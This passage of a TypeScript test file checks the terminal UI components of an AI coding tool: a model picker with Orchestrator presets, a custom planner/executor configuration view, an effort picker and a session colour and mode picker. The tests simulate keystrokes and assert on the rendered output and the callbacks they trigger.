    // Re-enter with Enter, then exit back to top-level list with Esc (without calling onClose)
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(instance.lastFrame() ?? "").toContain("Orchestrator Presets");
    await act(async () => {
      instance.stdin.write("\u001b");
      await new Promise((resolve) => setTimeout(resolve, 35));
    });
    expect(onClose).not.toHaveBeenCalled();
    expect(onSelect).not.toHaveBeenCalled();
    expect(instance.lastFrame() ?? "").toContain("Select Model");
    expect(instance.lastFrame() ?? "").toContain("▎ [OR] Orchestrator");
  });

  it("confirms mid-session switch in Orchestrator preset sub-view, returning to sub-view on Esc/n and selecting on Enter/y", async () => {
    const session = modelSession({
      modelId: "gemini-4-neon",
      availableModels: [
        { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
        {
          modelId: "gemini-pro-orchestrator-neon",
          name: "Orchestrator (Neon)",
        },
        { modelId: "gemini-pro-orchestrator", name: "Orchestrator (Carbon)" },
        {
          modelId: "gemini-pro-orchestrator-argon",
          name: "Orchestrator (Argon)",
        },
      ],
    });
    const onSelect = vi.fn();
    const onClose = vi.fn();

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ModelPicker, {
          session,
          hasHistory: true,
          onSelect,
          onClose,
        }),
      );
    });

    // Open Orchestrator preset sub-view and move to Carbon
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });

    expect(onSelect).not.toHaveBeenCalled();
    expect(onClose).not.toHaveBeenCalled();
    const confirmFrame = instance.lastFrame() ?? "";
    expect(confirmFrame).toContain("Switch to Orchestrator (Carbon)?");
    expect(confirmFrame.toLowerCase()).toContain("uncached");

    // 'n' returns to preset sub-view with Carbon still selected (not top-level list)
    await act(async () => {
      instance.stdin.write("n");
    });
    expect(onSelect).not.toHaveBeenCalled();
    expect(onClose).not.toHaveBeenCalled();
    expect(instance.lastFrame() ?? "").toContain("Orchestrator Presets");
    expect(instance.lastFrame() ?? "").toContain("❯ Carbon");

    // Re-enter confirmation and press Esc -> returns to preset sub-view
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect((instance.lastFrame() ?? "").toLowerCase()).toContain("uncached");
    await act(async () => {
      instance.stdin.write("\u001b");
      await new Promise((resolve) => setTimeout(resolve, 35));
    });
    expect(onSelect).not.toHaveBeenCalled();
    expect(onClose).not.toHaveBeenCalled();
    expect(instance.lastFrame() ?? "").toContain("Orchestrator Presets");
    expect(instance.lastFrame() ?? "").toContain("❯ Carbon");

    // Re-enter confirmation and press 'y' -> calls onSelect("gemini-pro-orchestrator", undefined)
    await act(async () => {
      instance.stdin.write("\r");
    });
    await act(async () => {
      instance.stdin.write("y");
    });
    expect(onSelect).toHaveBeenCalledTimes(1);
    expect(onSelect).toHaveBeenCalledWith("gemini-pro-orchestrator", undefined);
  });

  it("opens Custom Orchestrator from Orchestrator sub-view, cycles Planner/Executor models & inline Effort slider via Tab/←→/[], and applies via Enter or d (saveAsDefault)", async () => {
    const session = modelSession({
      modelId: "gemini-4-neon",
      thoughtLevel: "medium",
      availableModels: [
        { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
        { modelId: "gemini-4-carbon", name: "Gemini 4 Carbon" },
        { modelId: "gemini-4-hydrogen", name: "Gemini 4 Hydrogen" },
        { modelId: "gemini-pro-orchestrator-neon", name: "Orchestrator (Neon)" },
      ],
      availableThoughtLevels: [
        { value: "low", name: "Low" },
        { value: "medium", name: "Medium" },
        { value: "high", name: "High" },
      ],
      modelThoughtLevels: {
        "gemini-4-neon": ["low", "medium", "high"],
        "gemini-4-carbon": ["medium", "high", "xhigh"],
        "gemini-4-hydrogen": ["low", "medium", "xhigh"],
      },
    });
    const onSelect = vi.fn();
    const onSelectCustomOrchestrator = vi.fn();
    const onClose = vi.fn();

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ModelPicker, {
          session,
          hasHistory: false,
          columns: 100,
          onSelect,
          onSelectCustomOrchestrator,
          onClose,
        }),
      );
    });

    // Move to Orchestrator row (4th item: Neon, Carbon, Hydrogen, Orchestrator)
    for (let i = 0; i < 3; i += 1) {
      await act(async () => {
        instance.stdin.write("\u001b[B");
      });
    }
    await act(async () => {
      instance.stdin.write("\r");
    });

    let frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Custom Orchestrator");

    // Select Custom Orchestrator (top item)
    await act(async () => {
      instance.stdin.write("\r");
    });

    frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Custom Orchestrator");
    expect(frame).toContain("Planner");
    expect(frame).toContain("Executor");
    expect(frame).toContain("1 of 3");
    expect(frame).toContain("Effort");
    expect(frame).toContain("Tab model/effort");
    expect(frame).toContain("s save default");
    expect(frame).toContain("[Gemini 4 Neon]");

    // Cycle Planner model right -> Gemini 4 Carbon (2 of 3)
    await act(async () => {
      instance.stdin.write("\u001b[C");
    });
    frame = instance.lastFrame() ?? "";
    expect(frame).toContain("[Gemini 4 Carbon]");
    expect(frame).toContain("2 of 3");

    // Tab switches active column to Effort, then right arrow cycles Planner effort -> high
    await act(async () => {
      instance.stdin.write("\t");
    });
    await act(async () => {
      instance.stdin.write("\u001b[C");
    });
    expect(instance.lastFrame() ?? "").toContain("[high]");

    // Down arrow moves to Executor row (starts on Hydrogen, medium effort); right arrow cycles Executor effort -> xhigh
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\u001b[C");
    });
    expect((instance.lastFrame() ?? "").toLowerCase()).toContain("xhigh");

    // '[' adjusts Executor effort down directly back to medium, ']' adjusts back up to xhigh
    await act(async () => {
      instance.stdin.write("[");
    });
    expect((instance.lastFrame() ?? "").toLowerCase()).toContain("[medium]");
    await act(async () => {
      instance.stdin.write("]");
    });
    expect((instance.lastFrame() ?? "").toLowerCase()).toContain("[xhigh]");

    // Press Enter -> saveAsDefault: false
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onSelectCustomOrchestrator).toHaveBeenCalledTimes(1);
    expect(onSelectCustomOrchestrator).toHaveBeenLastCalledWith(
      {
        plannerModelId: "gemini-4-carbon",
        plannerEffort: "high",
        builderModelId: "gemini-4-hydrogen",
        builderEffort: "xhigh",
      },
      { saveAsDefault: false },
    );

    // Press 'd' -> saveAsDefault: true
    await act(async () => {
      instance.stdin.write("d");
    });
    expect(onSelectCustomOrchestrator).toHaveBeenCalledTimes(2);
    expect(onSelectCustomOrchestrator).toHaveBeenLastCalledWith(
      {
        plannerModelId: "gemini-4-carbon",
        plannerEffort: "high",
        builderModelId: "gemini-4-hydrogen",
        builderEffort: "xhigh",
      },
      { saveAsDefault: true },
    );
  });

  it("scopes Orchestrator active indicator and initial focus to role === 'planner' sessions only", async () => {
    const orchestratorConfig = {
      ...DEFAULT_ORCHESTRATOR_CONFIG,
      enabled: true,
      planner: { model: "gemini-4-neon", effort: "medium" as const },
      builder: { model: "gemini-4-hydrogen", effort: "medium" as const },
    };
    const baseModels = [
      { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
      { modelId: "gemini-4-hydrogen", name: "Gemini 4 Hydrogen" },
      { modelId: "gemini-pro-orchestrator-neon", name: "Orchestrator (Neon)" },
    ];

    // 1. Planner session: focuses Orchestrator row, shows ● active on Orchestrator (NOT Neon),
    //    and shows (active) on Custom Orchestrator in preset sub-view.
    const plannerSession = modelSession({
      sessionId: "s-planner",
      modelId: "gemini-4-neon",
      thoughtLevel: "medium",
      role: "planner",
      availableModels: baseModels,
    });
    let plannerInst!: ReturnType<typeof render>;
    await act(async () => {
      plannerInst = render(
        React.createElement(ModelPicker, {
          session: plannerSession,
          hasHistory: false,
          orchestratorConfig,
          columns: 100,
          onSelect: vi.fn(),
          onSelectCustomOrchestrator: vi.fn(),
          onClose: vi.fn(),
        }),
      );
    });

    const plannerFrame = plannerInst.lastFrame() ?? "";
    const plannerLines = plannerFrame.split("\n");
    const orchLine = plannerLines.find((l) => l.includes("[OR] Orchestrator")) ?? "";
    const neonLine = plannerLines.find((l) => l.includes("Gemini 4 Neon")) ?? "";
    expect(orchLine).toContain("▎ [OR] Orchestrator");
    expect(orchLine).toContain("● active");
    expect(neonLine).not.toContain("● active");

    // Pressing Enter opens Orchestrator Presets with Custom Orchestrator marked ● active
    await act(async () => {
      plannerInst.stdin.write("\r");
    });
    const presetFrame = plannerInst.lastFrame() ?? "";
    expect(presetFrame).toContain("Custom Orchestrator");
    expect(presetFrame).toContain("● active");
    await act(async () => {
      plannerInst.unmount();
    });

    // 2. Plain session (role undefined) even when orchestratorConfig.enabled is true:
    //    focuses Gemini 4 Neon with ● active, Orchestrator has NO active/custom badge,
    //    and Custom Orchestrator in preset sub-view has NO (active) badge.
    const plainSession = modelSession({
      sessionId: "s-plain",
      modelId: "gemini-4-neon",
      thoughtLevel: "medium",
      availableModels: baseModels,
    });
    let plainInst!: ReturnType<typeof render>;
    await act(async () => {
      plainInst = render(
        React.createElement(ModelPicker, {
          session: plainSession,
          hasHistory: false,
          orchestratorConfig,
          columns: 100,
          onSelect: vi.fn(),
          onSelectCustomOrchestrator: vi.fn(),
          onClose: vi.fn(),
        }),
      );
    });

    const plainFrame = plainInst.lastFrame() ?? "";
    const plainLines = plainFrame.split("\n");
    const plainOrchLine = plainLines.find((l) => l.includes("[OR] Orchestrator")) ?? "";
    const plainNeonLine = plainLines.find((l) => l.includes("Gemini 4 Neon")) ?? "";
    expect(plainNeonLine).toContain("▎");
    expect(plainNeonLine).toContain("● active");
    expect(plainOrchLine).not.toContain("● active");
    expect(plainOrchLine).not.toContain("(custom)");

    // Move down to Orchestrator row and open presets sub-view
    for (let i = 0; i < 2; i += 1) {
      await act(async () => {
        plainInst.stdin.write("\u001b[B");
      });
    }
    await act(async () => {
      plainInst.stdin.write("\r");
    });
    const plainPresetFrame = plainInst.lastFrame() ?? "";
    expect(plainPresetFrame).toContain("Custom Orchestrator");
    expect(plainPresetFrame).not.toContain("● active");
    await act(async () => {
      plainInst.unmount();
    });
  });

  it("confirms mid-session Planner model switch in Custom Orchestrator when hasHistory is true", async () => {
    const session = modelSession({
      modelId: "gemini-4-neon",
      availableModels: [
        { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
        { modelId: "gemini-4-carbon", name: "Gemini 4 Carbon" },
        { modelId: "gemini-4-hydrogen", name: "Gemini 4 Hydrogen" },
      ],
      modelThoughtLevels: {
        "gemini-4-neon": ["low", "medium", "high"],
        "gemini-4-carbon": ["medium", "high"],
        "gemini-4-hydrogen": ["low", "medium"],
      },
    });
    const onSelect = vi.fn();
    const onSelectCustomOrchestrator = vi.fn();
    const onClose = vi.fn();

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ModelPicker, {
          session,
          hasHistory: true,
          columns: 100,
          onSelect,
          onSelectCustomOrchestrator,
          onClose,
        }),
      );
    });

    // No built-in orchestrator presets: Orchestrator row is appended at the end and goes directly to Custom Orchestrator
    for (let i = 0; i < 3; i += 1) {
      await act(async () => {
        instance.stdin.write("\u001b[B");
      });
    }
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(instance.lastFrame() ?? "").toContain("Planner");
    expect(instance.lastFrame() ?? "").toContain("Executor");

    // Change Planner model from Neon to Carbon and press Enter -> triggers confirmation
    await act(async () => {
      instance.stdin.write("\u001b[C");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onSelectCustomOrchestrator).not.toHaveBeenCalled();
    expect((instance.lastFrame() ?? "").toLowerCase()).toContain("uncached");

    // 'n' cancels back to Custom Orchestrator
    await act(async () => {
      instance.stdin.write("n");
    });
    expect(instance.lastFrame() ?? "").toContain("Planner");
    expect(instance.lastFrame() ?? "").toContain("Executor");
    expect(onSelectCustomOrchestrator).not.toHaveBeenCalled();

    // Confirm with Enter -> y
    await act(async () => {
      instance.stdin.write("\r");
    });
    await act(async () => {
      instance.stdin.write("y");
    });
    expect(onSelectCustomOrchestrator).toHaveBeenCalledTimes(1);
    expect(onSelectCustomOrchestrator).toHaveBeenCalledWith(
      {
        plannerModelId: "gemini-4-carbon",
        plannerEffort: "medium",
        builderModelId: "gemini-4-hydrogen",
        builderEffort: "medium",
      },
      { saveAsDefault: false },
    );
  });

  it("renders gold [OR] badge, custom-only copy when no presets exist, and matches CustomOrchestratorView defaults in customSummary", async () => {
    // 1. Gold [OR] badge (truecolor #FDE68A -> 253;230;138, NOT Carbon gray #94A3B8 -> 148;163;184)
    //    and custom-only subtitle/footer when presets.length === 0
    const noPresetSession = modelSession({
      modelId: "gemini-4-neon",
      availableModels: [
        { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
        { modelId: "gemini-4-hydrogen", name: "Gemini 4 Hydrogen" },
      ],
    });
    const prevLevel = chalk.level;
    chalk.level = 3;
    try {
      let noPresetInst!: ReturnType<typeof render>;
      await act(async () => {
        noPresetInst = render(
          <ThemeProvider modelId="gemini-4-neon" colorMode="truecolor">
            <ModelPicker
              session={noPresetSession}
              hasHistory={false}
              columns={100}
              onSelect={vi.fn()}
              onSelectCustomOrchestrator={vi.fn()}
              onClose={vi.fn()}
            />
          </ThemeProvider>,
        );
      });
      // Move down to Orchestrator row
      for (let i = 0; i < 2; i += 1) {
        await act(async () => {
          noPresetInst.stdin.write("\u001b[B");
        });
      }
      const rawFrame = noPresetInst.lastFrame() ?? "";
      const plainFrame = rawFrame.replace(/\x1b\[[0-9;]*m/g, "");
      const rawOrchLine = rawFrame.split("\n").find((l) => l.includes("[OR]")) ?? "";
      const rawOrchBadge = rawOrchLine.slice(0, rawOrchLine.indexOf("Orchestrator"));
      expect(rawOrchBadge).toContain("38;2;253;230;138");
      expect(rawOrchBadge).not.toContain("38;2;148;163;184");
      expect(plainFrame).toContain("Configure custom Planner & Executor");
      expect(plainFrame).toContain("Enter / → Configure custom Orchestrator");
      expect(plainFrame).not.toContain("Planner + Executor presets");
      await act(async () => {
        noPresetInst.unmount();
      });
    } finally {
      chalk.level = prevLevel;
    }

    // 2. When current model is a built-in preset and orchestratorConfig is undefined,
    //    customSummary uses pickInitialPlannerModel/pickInitialBuilderModel (never a built-in preset).
    const presetSession = modelSession({
      modelId: "gemini-pro-orchestrator-neon",
      availableModels: [
        { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
        { modelId: "gemini-4-hydrogen", name: "Gemini 4 Hydrogen" },
        { modelId: "gemini-pro-orchestrator-neon", name: "Orchestrator (Neon)" },
      ],
    });
    let presetInst!: ReturnType<typeof render>;
    await act(async () => {
      presetInst = render(
        React.createElement(ModelPicker, {
          session: presetSession,
          hasHistory: false,
          columns: 110,
          onSelect: vi.fn(),
          onSelectCustomOrchestrator: vi.fn(),
          onClose: vi.fn(),
        }),
      );
    });
    // Preset is current, so Orchestrator row is initially focused; Enter opens preset view
    await act(async () => {
      presetInst.stdin.write("\r");
    });
    const presetViewFrame = (presetInst.lastFrame() ?? "").replace(/\x1b\[[0-9;]*m/g, "");
    expect(presetViewFrame).toContain("Custom Orchestrator");
    expect(presetViewFrame).toContain("Neon → Hydrogen(med)");
    expect(presetViewFrame).not.toContain("Orch·Ne →");
    expect(presetViewFrame).toContain("● active");
    await act(async () => {
      presetInst.unmount();
    });
  });

  it("fits CustomOrchestratorView within maxHeightRows on narrow terminals with xhigh warning", async () => {
    const session = modelSession({
      modelId: "gemini-4-neon",
      availableModels: [
        { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
        { modelId: "gemini-4-hydrogen", name: "Gemini 4 Hydrogen" },
      ],
      modelThoughtLevels: {
        "gemini-4-neon": ["low", "medium", "high"],
        "gemini-4-hydrogen": ["low", "medium", "high", "xhigh"],
      },
    });
    let inst!: ReturnType<typeof render>;
    await act(async () => {
      inst = render(
        React.createElement(CustomOrchestratorView, {
          session,
          models: session.availableModels,
          orchestratorConfig: {
            ...DEFAULT_ORCHESTRATOR_CONFIG,
            planner: { model: "gemini-4-neon", effort: "high" },
            builder: { model: "gemini-4-hydrogen", effort: "xhigh" },
          },
          columns: 60,
          maxHeightRows: 7,
          onApply: vi.fn(),
          onBack: vi.fn(),
        }),
      );
    });
    const frame = (inst.lastFrame() ?? "").replace(/\x1b\[[0-9;]*m/g, "");
    expect(frame).toContain("xhigh on executors");
    expect(frame.split("\n").length).toBeLessThanOrEqual(7);
    await act(async () => {
      inst.unmount();
    });
  });

  it.each([
    ["\u001b[B\u001b[C\r", { builderModelId: "gemini-4-neon", builderEffort: "medium" }],
    ["\t\u001b[C\r", { plannerModelId: "gemini-4-neon", plannerEffort: "xhigh" }],
  ])("CustomOrchestratorView applies what %j reached in one chunk", async (keys, expected) => {
    const session = modelSession({
      modelId: "gemini-4-neon",
      availableModels: [
        { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
        { modelId: "gemini-4-hydrogen", name: "Gemini 4 Hydrogen" },
      ],
      modelThoughtLevels: {
        "gemini-4-neon": ["low", "medium", "high"],
        "gemini-4-hydrogen": ["low", "medium", "high", "xhigh"],
      },
    });
    const onApply = vi.fn();
    let inst!: ReturnType<typeof render>;
    await act(async () => {
      inst = render(
        React.createElement(CustomOrchestratorView, {
          session,
          models: session.availableModels,
          orchestratorConfig: {
            ...DEFAULT_ORCHESTRATOR_CONFIG,
            planner: { model: "gemini-4-neon", effort: "high" },
            builder: { model: "gemini-4-hydrogen", effort: "medium" },
          },
          onApply,
          onBack: vi.fn(),
        }),
      );
    });
    await act(async () => {
      inst.stdin.write(keys);
    });
    expect(onApply).toHaveBeenCalledTimes(1);
    expect(onApply.mock.calls[0]![0]).toMatchObject(expected);
    await act(async () => {
      inst.unmount();
    });
  });

  it("preserves scroll window across arrow presses and respects tight maxHeightRows in OrchestratorPresetView", async () => {
    const session = modelSession({
      modelId: "gemini-4-neon",
      availableModels: [
        { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
        { modelId: "gemini-pro-orchestrator-neon", name: "Orchestrator (Neon)" },
        { modelId: "gemini-pro-orchestrator-argon", name: "Orchestrator (Argon)" },
        { modelId: "gemini-pro-orchestrator", name: "Orchestrator (Carbon)" },
      ],
    });
    let inst!: ReturnType<typeof render>;
    await act(async () => {
      inst = render(
        React.createElement(ModelPicker, {
          session,
          hasHistory: false,
          columns: 100,
          maxVisibleModels: 2,
          onSelect: vi.fn(),
          onSelectCustomOrchestrator: vi.fn(),
          onClose: vi.fn(),
        }),
      );
    });
    // Move to Orchestrator row and open preset view (4 items: Custom, Neon, Argon, Carbon; window = 2)
    await act(async () => {
      inst.stdin.write("\u001b[B");
    });
    await act(async () => {
      inst.stdin.write("\r");
    });
    // Move down twice: Custom (0) -> Neon (1) -> Argon (2), window is now [1, 2] (Neon, Argon)
    await act(async () => {
      inst.stdin.write("\u001b[B");
    });
    await act(async () => {
      inst.stdin.write("\u001b[B");
    });
    // Move up once to Neon (1): window must stay [1, 2] (Neon + Argon visible, NOT reset to [0, 1])
    await act(async () => {
      inst.stdin.write("\u001b[A");
    });
    const afterUp = (inst.lastFrame() ?? "").replace(/\x1b\[[0-9;]*m/g, "");
    expect(afterUp).toContain("❯ Neon");
    expect(afterUp).toContain("Argon");
    expect(afterUp).not.toContain("Custom Orchestrator");
    await act(async () => {
      inst.unmount();
    });

    // Tight maxHeightRows = 3 hides title so it doesn't overflow by 1 row
    let tightInst!: ReturnType<typeof render>;
    await act(async () => {
      tightInst = render(
        React.createElement(ModelPicker, {
          session,
          hasHistory: false,
          columns: 100,
          maxHeightRows: 3,
          onSelect: vi.fn(),
          onSelectCustomOrchestrator: vi.fn(),
          onClose: vi.fn(),
        }),
      );
    });
    await act(async () => {
      tightInst.stdin.write("\u001b[B");
    });
    await act(async () => {
      tightInst.stdin.write("\r");
    });
    const tightFrame = (tightInst.lastFrame() ?? "").replace(/\x1b\[[0-9;]*m/g, "");
    expect(tightFrame.split("\n").length).toBeLessThanOrEqual(3);
    await act(async () => {
      tightInst.unmount();
    });
  });
});

// ---- effort-picker ----
function effortSession(overrides: Partial<SessionState> = {}): SessionState {
  return {
    sessionId: "sess-1",
    cwd: "/workspace/supergravity",
    title: "Test Session",
    status: "idle",
    modelId: "gemini-4-neon",
    availableModels: [
      { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
      { modelId: "claude-opus-5-5", name: "Claude Opus 5.5" },
      { modelId: "gemini-pro-orchestrator-neon", name: "Orchestrator (Neon)" },
    ],
    modeId: "default",
    availableModes: [{ id: "default", name: "Default" }],
    thoughtLevel: "medium",
    availableThoughtLevels: [
      { value: "low", name: "Low" },
      { value: "medium", name: "Medium" },
      { value: "high", name: "High" },
      { value: "xhigh", name: "XHigh" },
    ],
    availableCommands: [],
    entries: [],
    activeTurn: null,
    pendingPermission: null,
    turnUsage: null,
    contextUsage: null,
    additionalDirectories: [],
    taskSteps: null,
    ...overrides,
  };
}

describe("EffortPicker", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("calls onSelect(level, { saveAsDefault: false }) on Enter", async () => {
    const onSelect = vi.fn();
    const onClose = vi.fn();
    const session = effortSession({ thoughtLevel: "medium" });

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(EffortPicker, { session, onSelect, onClose }));
    });

    await act(async () => {
      instance.stdin.write("\u001b[C");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });

    expect(onSelect).toHaveBeenCalledTimes(1);
    expect(onSelect).toHaveBeenCalledWith("high", { saveAsDefault: false });
    expect(onClose).not.toHaveBeenCalled();
  });

  it("calls onSelect(level, { saveAsDefault: true }) on s and S", async () => {
    const onSelect = vi.fn();
    const onClose = vi.fn();
    const session = effortSession({ thoughtLevel: "medium" });

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(EffortPicker, { session, onSelect, onClose }));
    });

    await act(async () => {
      instance.stdin.write("\u001b[C");
    });
    await act(async () => {
      instance.stdin.write("s");
    });

    expect(onSelect).toHaveBeenCalledTimes(1);
    expect(onSelect).toHaveBeenCalledWith("high", { saveAsDefault: true });

    await act(async () => {
      instance.stdin.write("S");
    });
    expect(onSelect).toHaveBeenCalledTimes(2);
    expect(onSelect).toHaveBeenLastCalledWith("high", { saveAsDefault: true });
    expect(onClose).not.toHaveBeenCalled();
  });

  it("shows fixed-effort notice when availableThoughtLevels is empty (Orchestrator) and closes on Enter or Esc", async () => {
    const onSelect = vi.fn();
    const onClose = vi.fn();
    const session = effortSession({
      modelId: "gemini-pro-orchestrator-neon",
      thoughtLevel: "",
      availableThoughtLevels: [],
    });

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(EffortPicker, { session, onSelect, onClose }));
    });

    expect(instance.lastFrame() ?? "").toContain(
      "Effort can't be changed for Orchestrator (Neon). Use /model to switch models.",
    );

    await act(async () => {
      instance.stdin.write("\u001b[C");
      instance.stdin.write("s");
    });
    expect(onSelect).not.toHaveBeenCalled();

    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onClose).toHaveBeenCalledTimes(1);
    expect(onSelect).not.toHaveBeenCalled();

    await act(async () => {
      instance.stdin.write("\u001b");
      await new Promise((resolve) => setTimeout(resolve, 35));
    });
    expect(onClose).toHaveBeenCalledTimes(2);
    expect(onSelect).not.toHaveBeenCalled();
  });

  it("shows measured effort multiplier when >= 5 turns exist for both target and default, and hides on default or < 5 turns", async () => {
    const statsTurns: TurnStatRecord[] = [
      ...Array.from({ length: 5 }, (_, i) => ({
        ts: 1000 + i,
        sessionId: "s-1",
        modelId: "gemini-4-neon",
        effort: "medium",
        inputTokens: 200,
        outputTokens: 200,
        cachedReadTokens: 0,
        cachedWriteTokens: 0,
        thoughtTokens: 100,
        totalTokens: 500,
      })),
      ...Array.from({ length: 5 }, (_, i) => ({
        ts: 2000 + i,
        sessionId: "s-1",
        modelId: "gemini-4-neon",
        effort: "high",
        inputTokens: 400,
        outputTokens: 400,
        cachedReadTokens: 0,
        cachedWriteTokens: 0,
        thoughtTokens: 200,
        totalTokens: 1000,
      })),
      // Only 3 turns for xhigh -> < 5, should not show multiplier
      ...Array.from({ length: 3 }, (_, i) => ({
        ts: 3000 + i,
        sessionId: "s-1",
        modelId: "gemini-4-neon",
        effort: "xhigh",
        inputTokens: 600,
        outputTokens: 600,
        cachedReadTokens: 0,
        cachedWriteTokens: 0,
        thoughtTokens: 300,
        totalTokens: 1500,
      })),
    ];

    const session = effortSession({
      modelId: "gemini-4-neon",
      thoughtLevel: "high",
    });
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(EffortPicker, {
          session,
          statsTurns,
          onSelect: vi.fn(),
          onClose: vi.fn(),
        } as React.ComponentProps<typeof EffortPicker>),
      );
    });

    expect(instance.lastFrame() ?? "").toContain("≈2× vs medium · your last 5 turns");

    // Move left to medium (the model's default level) -> multiplier hidden
    await act(async () => {
      instance.stdin.write("\u001b[D");
    });
    expect(instance.lastFrame() ?? "").not.toContain("vs medium");

    // Move right twice to xhigh (< 5 turns) -> multiplier hidden
    await act(async () => {
      instance.stdin.write("\u001b[C");
      instance.stdin.write("\u001b[C");
    });
    expect(instance.lastFrame() ?? "").not.toContain("vs medium");
  });
});

// ---- config-picker ----
function pickerSession(overrides: Partial<SessionState> = {}): SessionState {
  return {
    sessionId: "sess-1",
    cwd: "/workspace/supergravity",
    title: "Test Session",
    status: "idle",
    modelId: "gemini-2.5-pro",
    availableModels: [
      {
        modelId: "gemini-2.5-pro",
        name: "Gemini 2.5 Pro",
        description: "Reasoning model",
      },
      {
        modelId: "gemini-2.5-flash",
        name: "Gemini 2.5 Flash",
        description: "Fast model",
      },
    ],
    modeId: "default",
    availableModes: [
      { id: "default", name: "Default", description: "Ask before edits" },
      {
        id: "accept-edits",
        name: "Accept Edits",
        description: "Auto-approve file edits",
      },
    ],
    thoughtLevel: "low",
    availableThoughtLevels: [
      { value: "low", name: "Low" },
      { value: "high", name: "High" },
    ],
    availableCommands: [],
    entries: [],
    activeTurn: null,
    pendingPermission: null,
    turnUsage: null,
    contextUsage: null,
    additionalDirectories: [],
    taskSteps: null,
    ...overrides,
  };
}

describe("ConfigPicker", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("navigates modes with Down + Enter and calls onSelectConfig('mode', value)", async () => {
    const session = pickerSession({ modeId: "default" });
    const onSelectConfig = vi.fn();

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ConfigPicker, {
          kind: "mode",
          session,
          onSelectConfig,
          onClose: vi.fn(),
        }),
      );
    });

    expect(instance.lastFrame() ?? "").toContain("Select Mode");

    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });

    expect(onSelectConfig).toHaveBeenCalledWith("mode", "accept-edits");
  });

  it("renders ConfigPicker for kind='color' with 12 curated accents, legacy alias mapping, and colorMode resolution (#38)", async () => {
    expect(SESSION_ACCENT_COLORS).toEqual([
      "coral",
      "peach",
      "amber",
      "lime",
      "mint",
      "teal",
      "sky",
      "indigo",
      "lavender",
      "pink",
      "rose",
      "sand",
    ]);

    // Legacy aliases resolve to canonical names
    expect(normalizeSessionColor("cyan")).toBe("teal");
    expect(normalizeSessionColor("green")).toBe("mint");
    expect(normalizeSessionColor("yellow")).toBe("amber");
    expect(normalizeSessionColor("magenta")).toBe("lavender");
    expect(normalizeSessionColor("blue")).toBe("sky");
    expect(normalizeSessionColor("red")).toBe("coral");
    expect(normalizeSessionColor("white")).toBe("sand");
    expect(resolveValidSessionColor("cyan")).toBe("teal");
    expect(getSessionPillForeground("rose")).toBe("white");
    expect(getSessionPillForeground("coral")).toBe("black");

    // Ink color resolution across color modes
    expect(resolveSessionColorInk("coral", "truecolor")).toBe("#FB7185");
    expect(resolveSessionColorInk("coral", "ansi16")).toBe("redBright");
    expect(resolveSessionColorInk("coral", "none")).toBeUndefined();
    expect(resolveSessionColorInk("cyan", "truecolor")).toBe("#2DD4BF");
    expect(resolveSessionColorInk("cyan", "ansi16")).toBe("cyan");
    expect(resolveSessionColorInk(undefined, "truecolor")).toBeUndefined();

    const session = pickerSession();
    const onSelectColor = vi.fn();
    const onSelectConfig = vi.fn();

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ConfigPicker, {
          kind: "color",
          session,
          currentColor: "cyan", // legacy alias for "teal"
          onSelectConfig,
          onSelectColor,
          onClose: vi.fn(),
        }),
      );
    });

    const frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Select session color");
    expect(frame).toContain("teal");
    expect(frame).toContain("(current)");

    // Current is teal (index 6); press Down twice -> sky -> indigo, press Enter.
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });

    expect(onSelectColor).toHaveBeenCalledWith("indigo");
    expect(onSelectConfig).not.toHaveBeenCalled();
  });
});

// ---- settings-modal ----
function settingsSession(overrides: Partial<SessionState> = {}): SessionState {
  return {
    sessionId: "sess-1234",
    cwd: "/workspace/supergravity",
    title: "Refactor Settings",
    status: "idle",
    modelId: "gemini-2.5-pro",
    availableModels: [
      { modelId: "gemini-2.5-pro", name: "Gemini 2.5 Pro" },
      { modelId: "claude-opus-5-5", name: "Claude Opus 5.5" },
    ],
    modeId: "accept-edits",
    availableModes: [
      { id: "default", name: "Default" },
      { id: "accept-edits", name: "Accept Edits" },
    ],
    thoughtLevel: "high",
    availableThoughtLevels: [
      { value: "low", name: "Low" },
      { value: "medium", name: "Medium" },
      { value: "high", name: "High" },
    ],
    availableCommands: [],
    entries: [],
    activeTurn: null,
    pendingPermission: null,
